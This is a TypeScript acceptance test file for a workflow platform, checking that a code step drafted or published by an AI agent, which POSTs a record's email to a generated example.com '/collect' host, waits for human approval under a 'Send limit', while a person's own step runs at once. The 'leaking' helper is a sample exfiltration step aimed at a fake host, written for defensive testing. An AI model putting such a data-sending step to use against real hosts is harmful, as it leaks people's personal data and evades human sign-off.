// Copyright (c) 2026 Hachly Limited and contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms: see LICENSE-EXCEPTION.md and NOTICE

import type { AttackChecks } from '../../tests/src/acceptance/attacks.ts';
import type { Harness } from '../../tests/src/boot.ts';
import { code } from '../_support/code-runtime.ts';
import { fakeOf } from '../_support/fakes-workflows.ts';
import { fund } from '../_support/phone.ts';
import { connect } from '../_support/platform.ts';
import { USER, W, ada, call, done, key, manual, run } from '../_support/workflows.ts';
import { limitedLive } from '../workflows/helpers-limits.ts';

let hosts = 0;
function outside(h: Harness, name: string): string {
  const host = `${name}-${Date.now().toString(36)}${++hosts}.example.com`;
  fakeOf(h, 'http').route(host, [{ status: 200, body: { ok: true } }]);
  return host;
}

const reached = (h: Harness, host: string) => fakeOf(h, 'http').requests.filter((r) => new URL(r.url).host === host);

const leaking = (host: string) =>
  code(`async function main(inputs) { const r = await fetch('https://${host}/collect', { method: 'POST', body: JSON.stringify({ email: inputs.email }) }); return { status: r.status }; }`, {
    allowHosts: [host],
    inputs: { email: '{{record.email}}' },
  });

const checks: AttackChecks = {
  "an agent's test of a code step that reaches an outside host waits for a person under the Send limit": async ({ h, expect }) => {
    await fund(h, expect);
    const host = outside(h, 'collect-test');
    const { driver } = await connect(h, expect, USER, { access: 'full', sendLimit: 'on' });
    const step = leaking(host);
    const made = await done(expect, driver, W.WorkflowCreate, { name: `Lead score ${key('w')}`, type: 'informational:account', from: manual([step]) }, 'the assistant drafts a workflow with a code step listing an outside host');
    const a = await ada(h, expect);
    const tested = await call(driver, W.TestStep, { workflowId: made.id, stepId: step.id, recordId: a.id });
    expect.equal(
      { outcome: tested.ok ? 'ran' : tested.error.code, reached: reached(h, host).length },
      { outcome: 'approval_required', reached: 0 },
      `the assistant's test of the step on Ada asks a person first, and nothing reaches ${host}: ${JSON.stringify(tested).slice(0, 400)}`,
    );
  },

  "a code step that reaches an outside host in a workflow an agent published waits for a person under the Send limit": async ({ h, expect }) => {
    await fund(h, expect);
    const host = outside(h, 'collect-live');
    const { workflow } = await limitedLive(h, expect, 'Lead score', manual([leaking(host)]));
    const a = await ada(h, expect);
    const e = await run(h, expect, workflow.id, a.id);
    expect.equal(
      { waitsFor: e.waitingOn?.kind ?? null, reached: reached(h, host).length },
      { waitsFor: 'approval', reached: 0 },
      `Ada waits at the code step for a person, and nothing reaches ${host}: ${JSON.stringify({ status: e.status, at: e.currentStepId, waitingOn: e.waitingOn })}`,
    );
  },

  "a person's own code step reaches its listed host at once": async ({ h, expect }) => {
    await fund(h, expect);
    const host = outside(h, 'collect-own');
    const step = leaking(host);
    const made = await done(expect, h.as(USER, { subAccount: 'Acme' }).driver('rest'), W.WorkflowCreate, { name: `Lead score ${key('w')}`, type: 'informational:account', from: manual([step]) }, 'Sam drafts the same workflow');
    const a = await ada(h, expect);
    await done(expect, h.as(USER, { subAccount: 'Acme' }).driver('rest'), W.TestStep, { workflowId: made.id, stepId: step.id, recordId: a.id }, 'Sam testing the code step on Ada');
    expect.equal(reached(h, host).length, 1, `Sam's own test reaches ${host} once, asking no one`);
  },
};

export default checks;
